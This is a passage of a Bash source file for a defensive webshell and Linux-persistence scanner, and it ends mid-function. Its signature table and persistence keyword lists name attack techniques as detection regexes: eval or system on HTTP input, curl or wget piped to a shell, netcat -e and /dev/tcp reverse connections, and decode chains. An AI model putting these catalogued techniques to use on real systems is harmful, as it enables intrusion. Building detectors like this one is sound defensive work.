#!/usr/bin/env bash
# ============================================================================
#  intrusift.sh — Linux Threat Detection & Digital Forensics Scanner
# ----------------------------------------------------------------------------
#  "Find the Intrusion. Preserve the Evidence."
#
#  ALAT DEFENSIF (blue team / incident response):
#    - Deteksi berlapis: syntax (variasi pemanggilan fungsi berisiko), input
#      HTTP, obfuscasi (base64/gzip/rot13/hex), eksekusi, perilaku file
#      (upload/write/skrip tersembunyi), persistence Linux, dan korrelasi
#      kontekstual multi-indikator per file.
#    - Bahasa/platform: PHP, JSP, ASP/ASPX, Python, Perl/CGI, Shell, JS/Node,
#      konfigurasi web (.htaccess/.user.ini), persistence Linux.
#    - Lapisan multiline: pola lintas-baris di-flat-kan utk deteksi evasi
#      whitespace/newline.
#    - Pemeriksaan persistence DFIR: crontab, authorized_keys, systemd,
#      rc.local/init.d, ld.so.preload, sudoers, /tmp & /dev/shm, uid-0.
#    - Output: TXT, JSON, CSV, HTML (semua dibuat sekaligus).
#    - "--list-rules" menampilkan seluruh grep keyword yang dipakai.
#    - "--selftest" membuat fixture uji (non-fungsional) lalu memverifikasi
#      mesin deteksi & penulisan laporan.
#
#  Alat ini HANYA MEMBACA dan melaporkan; tidak mengubah/menghapus apa pun.
#  Butuh bash >= 4. Jalankan sebagai root agar pemeriksaan persistence lengkap.
#
#  Contoh:
#    ./intrusift.sh -d /var/www
#    ./intrusift.sh -d /var/www -d /home/user/public_html -o /tmp/rep
#    ./intrusift.sh --list-rules
#    ./intrusift.sh --selftest
# ============================================================================
set -o pipefail

VERSION="1.0.0"

if [[ -z "${BASH_VERSION:-}" ]] || (( BASH_VERSINFO[0] < 4 )); then
  echo "ERROR: butuh bash >= 4. Jalankan ulang dengan: bash $0" >&2
  exit 2
fi

# ----------------------------------------------------------------------------
# Konfigurasi default
# ----------------------------------------------------------------------------
WEBROOTS=()          # direktori webroot yang discan (bisa banyak via -d)
OUTDIR=""            # direktori output laporan
SYSROOT="/"          # akar sistem utk pemeriksaan persistence (dukung image mount)
DO_WEB=1; DO_PERSIST=1; DO_HEUR=1; DO_PROC=1
FAST=0
RECENT_DAYS=7
MAX_FILE_MB=64
QUIET=0
NO_COLOR=0
LIST_RULES=0
SELFTEST=0

SEV_ORDER=(CRITICAL HIGH MEDIUM LOW INFO)
N_CRIT=0; N_HIGH=0; N_MED=0; N_LOW=0; N_INFO=0
TOTAL_FINDINGS=0
CAPPED=0
MAX_FINDINGS=8000
DOTCOUNT=0
RECENTCOUNT=0

# Temuan (array paralel)
F_SEV=(); F_CAT=(); F_FILE=(); F_LINE=(); F_RULE=(); F_SNIP=(); F_NOTE=()
declare -A SEENKEY=()   # dedupe rule|file|line
declare -A HITCAP=()    # cap 3 temuan per rule per file
declare -A SEV_COUNT=()

RULE_SEV=(); RULE_CAT=(); RULE_ID=(); RULE_RE=(); RULE_NOTE=()

OUT_TXT=""; OUT_JSON=""; OUT_CSV=""; OUT_HTML=""
WORKDIR=""; ERRLOG=""; FILES_LIST=""; SUSALL=""; ALLLIST=""

# ----------------------------------------------------------------------------
# Warna & pesan
# ----------------------------------------------------------------------------
if [[ -t 1 && ${NO_COLOR} -eq 0 ]]; then
  C_RED=$'\033[1;31m'; C_YEL=$'\033[1;33m'; C_CYN=$'\033[1;36m'
  C_GRN=$'\033[1;32m'; C_DIM=$'\033[2m'; C_B=$'\033[1m'; C_0=$'\033[0m'
else
  C_RED=""; C_YEL=""; C_CYN=""; C_GRN=""; C_DIM=""; C_B=""; C_0=""
fi

log()  { (( QUIET )) && return 0; printf '%s\n' "$*"; }
hdr()  { log ""; log "${C_B}${C_CYN}== $* ==${C_0}"; }
warn() { log "${C_YEL}[!]${C_0} $*" >&2; }
errm() { printf '%s[✗]%s %s\n' "$C_RED" "$C_0" "$*" >&2; }
okm()  { log "${C_GRN}[✓]${C_0} $*"; }

sev_color() {
  case "$1" in
    CRITICAL) printf '%s' "$C_RED" ;;
    HIGH)     printf '%s' "$C_RED" ;;
    MEDIUM)   printf '%s' "$C_YEL" ;;
    LOW)      printf '%s' "$C_DIM" ;;
    *)        printf '' ;;
  esac
}

# ----------------------------------------------------------------------------
# Helper temuan
# ----------------------------------------------------------------------------
add_finding() {
  # add_finding SEV CATEGORY FILE LINE RULE SNIPPET NOTE
  local sev=$1 cat=$2 file=$3 line=$4 rule=$5 snip=$6 note=$7
  (( TOTAL_FINDINGS >= MAX_FINDINGS )) && { CAPPED=1; return 0; }
  local key="${rule}|${file}|${line}"
  [[ -n "${SEENKEY[$key]:-}" ]] && return 0
  SEENKEY[$key]=1
  local hkey="${rule}|${file}"
  local hc="${HITCAP[$hkey]:-0}"
  (( hc >= 3 )) && return 0
  HITCAP[$hkey]=$((hc + 1))
  # bersihkan snippet: buang char kontrol, tab -> spasi, potong 180 char
  snip=$(printf '%s' "$snip" | LC_ALL=C tr -d '\000-\010\013\014\016-\037' 2>/dev/null)
  snip=${snip//$'\t'/ }
  snip=${snip//$'\r'/}
  (( ${#snip} > 180 )) && snip="${snip:0:180}…"
  snip=${snip#"${snip%%[! ]*}"}      # trim kiri
  snip=${snip%"${snip##*[! ]}"}      # trim kanan
  F_SEV+=("$sev"); F_CAT+=("$cat"); F_FILE+=("$file"); F_LINE+=("$line")
  F_RULE+=("$rule"); F_SNIP+=("$snip"); F_NOTE+=("$note")
  TOTAL_FINDINGS=$((TOTAL_FINDINGS + 1))
  case "$sev" in
    CRITICAL) N_CRIT=$((N_CRIT+1)); SEV_COUNT[CRITICAL]=$N_CRIT ;;
    HIGH)     N_HIGH=$((N_HIGH+1)); SEV_COUNT[HIGH]=$N_HIGH ;;
    MEDIUM)   N_MED=$((N_MED+1));   SEV_COUNT[MEDIUM]=$N_MED ;;
    LOW)      N_LOW=$((N_LOW+1));   SEV_COUNT[LOW]=$N_LOW ;;
    *)        N_INFO=$((N_INFO+1)); SEV_COUNT[INFO]=$N_INFO ;;
  esac
  return 0
}

sev_count() { case "$1" in CRITICAL) echo $N_CRIT;; HIGH) echo $N_HIGH;; MEDIUM) echo $N_MED;; LOW) echo $N_LOW;; *) echo $N_INFO;; esac; }

# ----------------------------------------------------------------------------
# Escape utk penulis output
# ----------------------------------------------------------------------------
json_esc() {
  local s=$1
  s=${s//\\/\\\\}
  s=${s//\"/\\\"}
  s=${s//$'\t'/ }
  s=${s//$'\r'/}
  s=${s//$'\n'/ }
  printf '%s' "$s"
}
csv_esc() {
  local s=$1
  s=$(printf '%s' "$s" | LC_ALL=C tr -d '\000-\010\013\014\016-\037' 2>/dev/null)
  s=${s//\"/\"\"}
  printf '"%s"' "$s"
}
html_esc() {
  printf '%s' "$1" | sed -e 's/&/\&amp;/g' -e 's/</\&lt;/g' -e 's/>/\&gt;/g' -e 's/"/\&quot;/g'
}

# ----------------------------------------------------------------------------
# Bantuan & daftar aturan
# ----------------------------------------------------------------------------
usage() {
cat <<EOF
intrusift.sh v${VERSION} — Linux Threat Detection & Digital Forensics Scanner
"Find the Intrusion. Preserve the Evidence."

PAKAI:
  ./intrusift.sh -d /var/www [opsi]
  ./intrusift.sh -d /var/www -d /srv/www  (banyak webroot)
  ./intrusift.sh --list-rules     (tampilkan semua grep keyword)
  ./intrusift.sh --selftest       (uji mesin deteksi dgn fixture inert)
  ./intrusift.sh --version        (tampilkan versi)

OPS:
  -d, --dir DIR         webroot/direktori yang discan (bisa diulang).
                        Tanpa -d, lokasi umum dicoba otomatis
                        (/var/www, /var/www/html, /usr/share/nginx/html, /srv).
  -o, --outdir DIR      direktori output (default: ./intrusift-report-<timestamp>)
      --sysroot DIR     akar sistem utk cek persistence (default /).
                        Peka cek image/disk yang di-mount: --sysroot /mnt/disk
      --fast            hanya signature grep (tanpa heuristik, persistence, proses)
      --no-heuristics   tanpa heuristik nama file/obfuscasi
      --no-persistence  tanpa pemeriksaan persistence DFIR
      --no-process      tanpa cek proses live
      --recent-days N   file web dimodifikasi N hari terakhir dilaporkan (default 7)
      --max-size MB     lewati file > MB (default 64)
      --list-rules      tampilkan semua aturan grep (keyword, severity, arti)
      --selftest        uji diri: fixture inert + verifikasi deteksi & laporan
  -q                    senyap (hanya laporan)
      --no-color        tanpa warna
      --version         tampilkan versi
  -h, --help            bantuan ini

OUTPUT (semua dibuat di OUTDIR):
  report.txt   laporan manusia      report.json  terstruktur (machine-readable)
  report.csv   untuk spreadsheet    report.html  ringkasan interaktif

EXIT CODE: 0 = bersih/tanpa CRITICAL-HIGH; 1 = ada temuan CRITICAL/HIGH; 2 = salah pakai.
EOF
}

list_rules() {
  load_rules
  printf '%-9s %-9s %-22s %s\n' "SEVERITY" "BAHASA" "ID" "GREP KEYWORD / ARTI"
  printf '%s\n' "--------------------------------------------------------------------------------"
  local i
  for i in "${!RULE_ID[@]}"; do
    printf '%-9s %-9s %-22s %s\n' "${RULE_SEV[$i]}" "${RULE_CAT[$i]}" "${RULE_ID[$i]}" "${RULE_RE[$i]}"
    printf '%s\n' "          catatan: ${RULE_NOTE[$i]}"
  done
  printf '%s\n' "--------------------------------------------------------------------------------"
  printf 'Total aturan: %d\n' "${#RULE_ID[@]}"
}

# ----------------------------------------------------------------------------
# Parse argumen CLI
# ----------------------------------------------------------------------------
parse_args() {
  while [[ $# -gt 0 ]]; do
    case "$1" in
      -d|--dir)      WEBROOTS+=("${2:?}"); shift 2 ;;
      -o|--outdir)   OUTDIR="$2"; shift 2 ;;
      --sysroot)     SYSROOT="${2%/}"; [[ -z "$SYSROOT" ]] && SYSROOT="/"; shift 2 ;;
      --fast)        FAST=1; DO_HEUR=0; DO_PERSIST=0; DO_PROC=0; shift ;;
      --no-heuristics)  DO_HEUR=0; shift ;;
      --no-persistence) DO_PERSIST=0; shift ;;
      --no-process)     DO_PROC=0; shift ;;
      --recent-days) RECENT_DAYS="${2:?}"; shift 2 ;;
      --max-size)    MAX_FILE_MB="${2:?}"; shift 2 ;;
      --list-rules)  LIST_RULES=1; shift ;;
      --selftest)    SELFTEST=1; shift ;;
      -q|--quiet)    QUIET=1; shift ;;
      --no-color)    NO_COLOR=1; shift ;;
      -h|--help)     usage; exit 0 ;;
      --version)     echo "intrusift.sh v${VERSION}"; exit 0 ;;
      *)             errm "argumen tidak dikenal: $1"; usage; exit 2 ;;
    esac
  done
  if (( LIST_RULES )); then list_rules; exit 0; fi
  if [[ ${#WEBROOTS[@]} -eq 0 && ${SELFTEST} -eq 0 ]]; then
    local d
    for d in /var/www /var/www/html /usr/share/nginx/html /srv /opt/lampp/htdocs /home/*/public_html; do
      [[ -d "$d" ]] && WEBROOTS+=("$d")
    done
    if [[ ${#WEBROOTS[@]} -eq 0 ]]; then
      errm "Tidak ada webroot ditemukan otomatis. Gunakan: -d /path/ke/webroot"
      exit 2
    fi
    warn "Tanpa -d; memakai webroot terdeteksi: ${WEBROOTS[*]}"
  fi
  if [[ -z "$OUTDIR" ]]; then
    OUTDIR="$PWD/intrusift-report-$(date +%Y%m%d-%H%M%S)"
  fi
  # absolutisasi: scan_root melakukan pushd ke webroot; work files harus tetap valid
  case "$OUTDIR" in
    /*) ;;
    *)  OUTDIR="$PWD/$OUTDIR" ;;
  esac
  mkdir -p "$OUTDIR" || { errm "Tidak bisa membuat OUTDIR: $OUTDIR"; exit 2; }
  OUTDIR=$(cd "$OUTDIR" && pwd)
}

# ----------------------------------------------------------------------------
# Aturan signature (format: SEV~BAHASA~ID~REGEX_ERE~CATATAN)
# ----------------------------------------------------------------------------
load_rules() {
  (( ${#RULE_ID[@]} > 0 )) && return 0
  local sev cat id re note
  while IFS='~' read -r sev cat id re note; do
    [[ "$sev" =~ ^(CRITICAL|HIGH|MEDIUM|LOW|INFO)$ ]] || continue
    [[ -z "$id" ]] && continue
    RULE_SEV+=("$sev"); RULE_CAT+=("$cat"); RULE_ID+=("$id")
    RULE_RE+=("$re");   RULE_NOTE+=("$note")
  done <<'RULES'
CRITICAL~php~EVAL_INPUT~\beval\s*(/\*[^*]*\*/)?\s*\(\s*\$_(GET|POST|REQUEST|COOKIE|SERVER|FILES)~eval() dengan input HTTP (toleran komentar) — RCE nyaris pasti
CRITICAL~php~ASSERT_INPUT~[^.a-zA-Z0-9_:>]assert\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)@^assert\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~assert() sebagai eval alternatif dengan input HTTP
CRITICAL~php~SUPERGLOBAL_CALL~\$_(GET|POST|REQUEST|COOKIE)\[[^]]{1,60}\]\s*\(~superglobal dipanggil sebagai fungsi: $_GET['f']($arg) pola khas webshell
CRITICAL~php~VARFUNC_INPUT~\$\w+\s*\(\s*\$_(GET|POST|REQUEST|COOKIE|SERVER)\s*\[~fungsi via variabel ($f) menerima input berindeks: $f($_POST['c'])
CRITICAL~php~CMD_INPUT~(system|shell_exec|passthru|exec|popen|proc_open)\s*\([^;]{0,80}\$_(GET|POST|REQUEST|COOKIE|SERVER|FILES)~eksekusi perintah yang menyertai input HTTP — RCE
CRITICAL~php~INCLUDE_INPUT~\b(include|require)(_once)?\s*\(?\s*\$_(GET|POST|REQUEST|COOKIE)~include/require dari input HTTP (RFI/LFI backdoor)
CRITICAL~php~WRITE_INPUT~file_put_contents\s*\([^;]{0,80}\$_(GET|POST|REQUEST|FILES|COOKIE)~menulis file dari input HTTP — uploader shell
CRITICAL~php~UPLOAD_INPUT~move_uploaded_file\s*\([^;]{0,80}\$_(POST|REQUEST|GET|COOKIE)~tujuan upload dikendalikan input selain FILES — dropper
CRITICAL~php~PREG_E~preg_replace\s*\(\s*['"][^'"]{0,120}/e['"]~preg_replace dengan modifier /e = eval tersembunyi (PHP <7)
CRITICAL~php~CALLUSER_RCE~call_user_func(_array)?\s*\(\s*['"]?(assert|eval|system|shell_exec|passthru|exec|base64_decode)~call_user_func ke fungsi eksekusi/decode
CRITICAL~php~DECODE_INPUT~(base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~payload di-decode langsung dari input HTTP
CRITICAL~php~EVAL_DECODE_CHAIN~\beval\s*\(\s*(base64_decode|gzinflate|gzuncompress|str_rot13)\s*\(~eval(gzinflate(base64_decode(...))) rantai decode klasik
CRITICAL~php~DECODE_CHAIN~((base64_decode|gzinflate|gzuncompress|str_rot13)\s*\(\s*){2,}~dua fungsi decode berantai tanpa input — payload tersembunyi
CRITICAL~names~WEBSHELL_NAMES~(FilesMan|c99shell|r57shell|\bwso\b|b374k|IndoXploit|w4ck1ng|AnonGhost|EgY_SpIdEr|jspSpy|AspxSpy|AspSpy|hacktool)~nama webshell terkenal muncul di file
CRITICAL~jsp~JSP_RUNTIME~Runtime\s*\.\s*getRuntime\s*\(\s*\)\s*\.\s*exec~eksekusi perintah OS dari JSP (toleran spasi)
CRITICAL~jsp~JSP_EXEC_PARAM~Runtime\s*\.\s*getRuntime\s*\(\s*\)\s*\.\s*exec\s*\([^;]{0,60}getParameter|getParameter\s*\([^;]{0,60}\)[^;]{0,40}Runtime\s*\.\s*getRuntime|new\s+ProcessBuilder\s*\([^;]{0,60}getParameter|getParameter\s*\([^;]{0,60}\)[^;]{0,40}new\s+ProcessBuilder~parameter request diteruskan ke Runtime.exec/ProcessBuilder
CRITICAL~jsp~JSP_EVAL_PARAM~eval\s*\([^;]{0,80}getParameter|getParameter\s*\([^;]{0,60}\)\s*;?[^;]{0,40}eval\s*\(~ScriptEngine.eval dengan parameter request
CRITICAL~asp~ASP_EVAL~(eval|ExecuteGlobal|Execute)\s*\(\s*Request[\.\[(]~eval/Execute/ExecuteGlobal(Request[...]) pola China Chopper ASP
CRITICAL~asp~ASPX_PROC_REQ~Process\.Start\s*\([^;]{0,80}Request\s*\[~Process.Start dengan request ASP.NET — RCE
CRITICAL~js~JS_EXEC_INPUT~(eval|new\s+Function)\s*\(\s*(atob|Buffer\.from|req\.(body|query|params|headers))|(exec|execSync|spawn)\s*\(\s*(atob|req\.(body|query|params|headers))~eval/Function/exec Node.js dengan argumen input eksternal/atob — RCE
CRITICAL~pypl~PY_EXEC_INPUT~os\.system\s*\([^)]*(argv|environ|input|form|request)|subprocess\.[a-z_]+\s*\([^)]*(argv|environ|input|form|request|shell\s*=\s*True)~os.system/subprocess dengan input luar — RCE CGI
CRITICAL~pypl~PY_EVAL_INPUT~[^.a-zA-Z0-9_:>](eval|exec)\s*\(\s*(request|input|base64|os\.environ|sys\.argv)@^(eval|exec)\s*\(\s*(request|input|base64|os\.environ|sys\.argv)~eval/exec atas data eksternal (CGI)
CRITICAL~pypl~PL_SYS_INPUT~system\s*\([^)]*(param|ENV|ARGV)~system() Perl dengan input CGI/argv
HIGH~php~SYSTEM_STANDALONE~[^.a-zA-Z0-9_:>]system\s*\(@^system\s*\(~system() di file web (triase: bisa code framework)
HIGH~php~EXEC_STANDALONE~[^.a-zA-Z0-9_:>]exec\s*\(@^exec\s*\(~exec() di file web (abaikan .exec( milik JS/RegExp)
HIGH~php~SHELLFUNCS~(shell_exec|passthru|popen|proc_open|pcntl_exec)\s*\(~fungsi eksekusi proses di file web
HIGH~php~DROPPER~(file_put_contents|fwrite|fputs)[^;]{0,120}(base64_decode|gzinflate|str_rot13)|(base64_decode|gzinflate|str_rot13)[^;]{0,120}(file_put_contents|fwrite|fputs)~menulis hasil decode ke disk — dropper
HIGH~php~B64_PAYLOAD~(base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin)\s*\(\s*['"][A-Za-z0-9+/]{80,}={0,2}['"]~decode string base64 panjang yang di-hardcode
HIGH~php~CHAIN_CHR~(chr\(\d+\)\s*\.\s*){5,}~rantai chr() — obfuscasi karakter demi karakter
HIGH~generic~HEX_OBFUS~(\\x[0-9a-fA-F]{2}){32,}~runtunan hex \\xHH >=32 byte — payload hex-encoded
HIGH~generic~HEX_EVAL~(\\x65\\x76\\x61\\x6c|\\x73\\x79\\x73\\x74\\x65\\x6d)~nama fungsi eval/system di-encode hex (\\x65\\x76\\x61\\x6c)
MEDIUM~generic~B64_BLOB~['"][A-Za-z0-9+/]{300,}={0,2}['"]~blob base64 sangat panjang di file skrip (sertifikat/font sah juga memicu)
HIGH~generic~SHELL_DOWNPIPE~(curl|wget)[^|]{0,120}\|[[:space:]]*(ba|z)?sh\b@^(curl|wget)[^|]{0,120}\|[[:space:]]*(ba|z)?sh\b~curl/wget di-pipe ke shell — dropper klasik
HIGH~generic~SHELL_REVCONN~\b(nc|ncat|netcat)\b[^;]{0,60} +-e\b|/dev/tcp/~pola koneksi balik netcat /dev/tcp
HIGH~js~JS_CHILDPROC~child_process|execSync\s*\(|spawnSync\s*\(~child_process/execSync di JS/Node
HIGH~jsp~JSP_PROC~new\s+ProcessBuilder~ProcessBuilder di JSP
HIGH~jsp~JSP_SHELL~<%[^%]{0,120}(cmd\.exe|/bin/(ba|z)?sh)|(cmd\.exe|/bin/(ba|z)?sh)[^%]{0,120}%>~pemanggilan shell OS di dalam scriptlet JSP
HIGH~asp~ASP_WSH~(WSCRIPT\.SHELL|Shell\.Application|ProcessStartInfo|Process\.Start)~objek eksekusi shell Windows di ASP/ASPX
HIGH~pypl~PY_SHELLTRUE~shell\s*=\s*True~subprocess dengan shell=True
HIGH~pypl~PY_PICKLE~pickle\.loads?\s*\(~pickle.loads = RCE via deserialisasi
HIGH~pypl~PL_PIPE~open\s*\([^)]*\|~open dengan pipe di Perl — eksekusi perintah
HIGH~pypl~PY_B64_INPUT~b64decode\s*\([^)]*(argv|environ|input|request|form)~b64decode atas input eksternal
MEDIUM~php~EVAL_GENERIC~[^.a-zA-Z0-9_:>]eval\s*(/\*[^*]*\*/)?\s*\(@^eval\s*(/\*[^*]*\*/)?\s*\(~eval() semua bentuk argumen (triase: konteks menentukan)
MEDIUM~php~ASSERT_GENERIC~[^.a-zA-Z0-9_:>]assert\s*(/\*[^*]*\*/)?\s*\(@^assert\s*(/\*[^*]*\*/)?\s*\(~assert() (triase)
MEDIUM~php~CREATE_FUNC~create_function\s*\(~create_function (deprecated, vektor RCE lama)
MEDIUM~php~EXTRACT_INPUT~\bextract\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~extract input HTTP — variable overwrite
MEDIUM~php~MD5_TOKEN~\bmd5\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~md5(input) pola token auth webshell
MEDIUM~php~PARAM_SHELLNAME~\$_(GET|POST|REQUEST|COOKIE)\[['"](cmd|shell|exec|eval|pass|pwd|z0|z1|ant|c|x|w)['"]\]~parameter bernama cmd/pass/z0/z1 dst — khas webshell
MEDIUM~php~BACKDOOR_TRIGGER~\$_(GET|POST|REQUEST|COOKIE)\[[^]]{1,60}(pass|key|auth|cmd|shell|exec)[^]]{0,40}\]\s*==?\s*['"][^'"]{2,}~perbandingan parameter rahasia — pintu belakang
MEDIUM~php~DECODE_FUNCS~(gzinflate|gzuncompress|gzdecode)\s*\(~fungsi decompress di skrip web
MEDIUM~php~OBF_MISC~(hex2bin\s*\(|pack\s*\(\s*['"]H\*['"])~hex2bin/pack H* — obfuscasi
MEDIUM~php~UPLOAD_MOVE~move_uploaded_file\s*\(~penanganan upload (triase: pastikan ada validasi ekstensi)
MEDIUM~php~CHMOD777~chmod\s*\([^)]*\b0?777\b~chmod 777 dari skrip web
MEDIUM~php~CURL_URL~curl_(exec|init)\s*\(\s*['"]https?://~curl ke URL hardcoded (downloader?)
MEDIUM~jsp~JSP_CIPHER~(getParameter[^;]{0,80}Cipher|Cipher[^;]{0,80}getParameter|Base64[^;]{0,60}getParameter)~parameter request diteruskan ke Cipher/Base64
MEDIUM~js~JS_VM~vm\.runIn(New)?Context\s*\(|new\s+Function\s*\(~evaluasi kode dinamis di Node (vm/new Function)
MEDIUM~asp~ASP_STREAM~(ADODB\.Stream|BinaryRead|SaveToFile)~ADODB.Stream/BinaryRead pola uploader ASP
MEDIUM~asp~ASP_XMLHTTP~(Microsoft\.XMLHTTP|MSXML2\.ServerXMLHTTP)~komponen downloader ASP
MEDIUM~pypl~PY_YAML~yaml\.load\s*\(~yaml.load tanpa SafeLoader
MEDIUM~pypl~PY_IMPORT~__import__\s*\(~__import__ dinamis
MEDIUM~names~WEBSHELL_NAMES_SOFT~(webshell|backdoor|shellbot)~kata webshell/backdoor/shellbot di kode (bisa komentar plugin security)
LOW~php~FILEPUT_GENERIC~file_put_contents\s*\(~penulisan file (triase)
LOW~php~B64_STANDALONE~(base64_decode|str_rot13)\s*\(~decode sederhana (umum di app sah)
LOW~php~PHPINFO~phpinfo\s*\(~phpinfo() terekspos
LOW~php~SETT~\b(set_time_limit\s*\(\s*0\s*\)|ignore_user_abort\s*\()~set_time_limit(0)/ignore_user_abort — ciri task panjang/webshell
LOW~php~SYMLINK~[^.a-zA-Z0-9_:>]symlink\s*\(@^symlink\s*\(~symlink()
LOW~php~PUTENV~putenv\s*\(~putenv()
LOW~php~FGU_URL~file_get_contents\s*\(\s*['"]https?://~file_get_contents ke URL (umum di API sah)
LOW~php~MAIL~[^.a-zA-Z0-9_:>]mail\s*\(@^mail\s*\(~mail() (bisa spam keluar)
LOW~generic~VAR_INCLUDE~(include|require)(_once)?\s*\(?\s*\$\w~include variabel (triase template engine)

RULES

  # Prefilter: token minimal yang harus ada di file agar masuk detail pass.
  # Sengaja over-inclusive; keputusan akhir tetap oleh aturan di atas.
  PRE_FILTER='eval|assert\(|base64|gzinflate|gzuncompress|gzdecode|str_rot13|preg_replace|create_function|call_user_func|shell_exec|passthru|popen|proc_open|pcntl_exec|system\(|exec\(|include|require|file_put_contents|fwrite|fputs|md5\(|chr\(|hex2bin|pack\(|move_uploaded_file|phpinfo|set_time_limit|ignore_user_abort|chmod\(|symlink\(|putenv|curl_exec|curl_init|curl|wget|file_get_contents|mail\(|\$_(GET|POST|REQUEST|COOKIE|SERVER|FILES|SESSION)|[A-Za-z0-9+/]{300,}|\\x[0-9a-fA-F]{2}|FilesMan|c99shell|r57shell|wso|b374k|IndoXploit|w4ck1ng|AnonGhost|EgY_SpIdEr|jspSpy|AspxSpy|AspSpy|hacktool|webshell|backdoor|shellbot|Runtime|ProcessBuilder|getParameter|ScriptEngine|WSCRIPT|Shell\.Application|ProcessStartInfo|Process\.Start|ADODB|BinaryRead|SaveToFile|XMLHTTP|cmd\.exe|/bin/sh|/bin/bash|os\.system|subprocess|pickle|yaml\.load|__import__|sys\.argv|os\.environ|param\(|ENV\{|ARGV|b64decode|atob\(|child_process|execSync|spawnSync|runInContext|new[[:space:]]+Function|vm\.runIn|ExecuteGlobal|Request\[|dev/tcp|ncat|netcat|\|[[:space:]]*(ba|z)?sh|shell[[:space:]]*=[[:space:]]*True|open\([^)]*\||`'
  return 0
}

# Keyword persistence yang dicurigai di cron/systemd/init/rc
PK_SUSPECT='(curl|wget|ncat|/dev/tcp|base64|python[0-9]? +-c|perl +-e|php +-r|/tmp/|/dev/shm|chmod +777|https?://|bash +-c|sh +-c|\.sh +-|\| *sh)'
PK_EXEC='(curl|wget|ncat|/dev/tcp|base64|python[0-9]? +-c|perl +-e|php +-r|/tmp/|/dev/shm|chmod +777|bash +-c|sh +-c)'
PK_INIT='(curl|wget|ncat|/dev/tcp|base64|python[0-9]? +-c|perl +-e|php +-r|chmod +777|bash +-c|sh +-c)'
PK_HTACCESS='(auto_prepend_file|auto_append_file|AddType[[:space:]]+application/x-httpd-php|AddHandler[[:space:]]+application/x-httpd-php|php_flag[[:space:]]+engine[[:space:]]+off)'

# ----------------------------------------------------------------------------
# Heuristik nama file (rel = path relatif dari webroot, tanpa ./
# ----------------------------------------------------------------------------
name_checks() {
  (( DO_HEUR )) || return 0
  local rel=$1 base drel
  base="${rel##*/}"
  drel="${rel,,}"
  # double extension terbalik: image.php.jpg dsb.
  if [[ $drel =~ \.(php[0-9]?|phtml)\.(jpg|jpeg|png|gif|bmp|css|js|txt|pdf|docx?|xlsx?|html?|xml|log|ico)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 DOUBLE_EXT "nama: $base" \
      "Double extension (skrip PHP menyamar sebagai media/dokumen). Cek konten dengan: head -c 200 '$rel'"
  fi
  # image.php / image.asp : skrip setelah ekstensi media
  if [[ $drel =~ \.(jpg|jpeg|png|gif|bmp|pdf|xml|css|js)\.(php[0-9]?|phtml|jsp|jspx|asp|aspx)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 IMG_SCRIPT "nama: $base" \
      "Ekstensi media diikuti ekstensi skrip — pola upload bypass."
  fi
  # dotfile skrip tersembunyi (.x.php)
  if [[ $base =~ ^\.[^./][^/]*\.(php[0-9]?|phtml|jsp|jspx|asp|aspx|py|pl|cgi|sh)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 HIDDEN_SCRIPT "nama: $base" \
      "Skrip tersembunyi (dotfile). Backdoor sering dinamai begini."
  fi
  # nama hash panjang / acuan
  if [[ $base =~ ^[0-9a-f]{16,}\.(php[0-9]?|phtml)$ ]]; then
    add_finding MEDIUM heuristik "$rel" 0 HASH_NAME "nama: $base" \
      "Nama file heksadesimal panjang — khas shell yang di-drop oleh malware."
  fi
  if [[ $base =~ ^[a-z0-9_]{28,}\.(php[0-9]?|phtml)$ ]]; then
    add_finding MEDIUM heuristik "$rel" 0 LONG_NAME "nama: $base" \
      "Nama file acak panjang — perlu triase manual."
  fi
  # skrip di direktori upload/media (nama direktori harus lowercase — hindari FP
  # dari namespace PHP berkapital seperti App/Files/Image milik framework).
  # Carve-out: manifest aset resmi WP (*.asset.php, *-manifest.php, *-packages.php)
  if [[ $rel =~ (^|/)(uploads?|files?|media|images?|img|assets|attachments|gallery|tmp|temp)/ && $drel =~ \.(php[0-9]?|phtml|jsp|jspx|asp|aspx|py|pl|cgi)$ ]] \
     && [[ ! $base =~ (\.(asset|deps)\.php|-manifest\.php|-packages\.php)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 UPLOAD_DIR_SCRIPT "nama: $base" \
      "Skrip di dalam direktori upload/media — seharusnya tidak ada."
  fi
  # backup file skrip terekspos
  if [[ $drel =~ \.(php[0-9]?|phtml|jsp|asp|aspx|py|pl)\.(bak|old|orig|save|swp|swo|dist)$ ]]; then
    add_finding MEDIUM heuristik "$rel" 0 BACKUP_SCRIPT "nama: $base" \
      "Backup skrip bisa diakses publik — bocor source code."
  fi
  # dotfile lain (listing INFO, kecuali whitelist)
  if (( DOTCOUNT < 50 )) && [[ $base == .* && $base != "." && $base != ".." ]]; then
    case "$base" in
      .htaccess|.user.ini|.gitignore|.gitattributes|.ftpquota|.DS_Store|.env) ;;
      *) add_finding INFO heuristik "$rel" 0 DOTFILE "nama: $base" \
           "Dotfile di webroot (triase cepat apakah dikenal)."; DOTCOUNT=$((DOTCOUNT+1)) ;;
    esac
  fi
  return 0
}

# ----------------------------------------------------------------------------
# Pemeriksaan khusus webroot: .htaccess/.user.ini, .env, .git, poliglot, recent
# ----------------------------------------------------------------------------
webroot_extras() {
  local root=$1
  # .htaccess / .user.ini tampering
  if (( DO_HEUR )); then
    while IFS= read -r -d '' f; do
      local rel=${f#./}
      mapfile -t HITS < <(grep -H -E -i -n -a -- "$PK_HTACCESS" "$f" 2>>"$ERRLOG")
      local h p ln snip rest
      for h in "${HITS[@]}"; do
        p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
        [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
        add_finding HIGH htaccess "${root}/${p#./}" "$ln" HTACCESS_TAMPER "$snip" \
          "auto_prepend_file/AddType php di .htaccess/.user.ini — teknik persistence PHP umum."
      done
    done < <(find . -maxdepth 6 \( -name .htaccess -o -name .user.ini \) -type f -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG")
  fi
  # .env terekspos di webroot
  if (( DO_HEUR )); then
    while IFS= read -r -d '' f; do
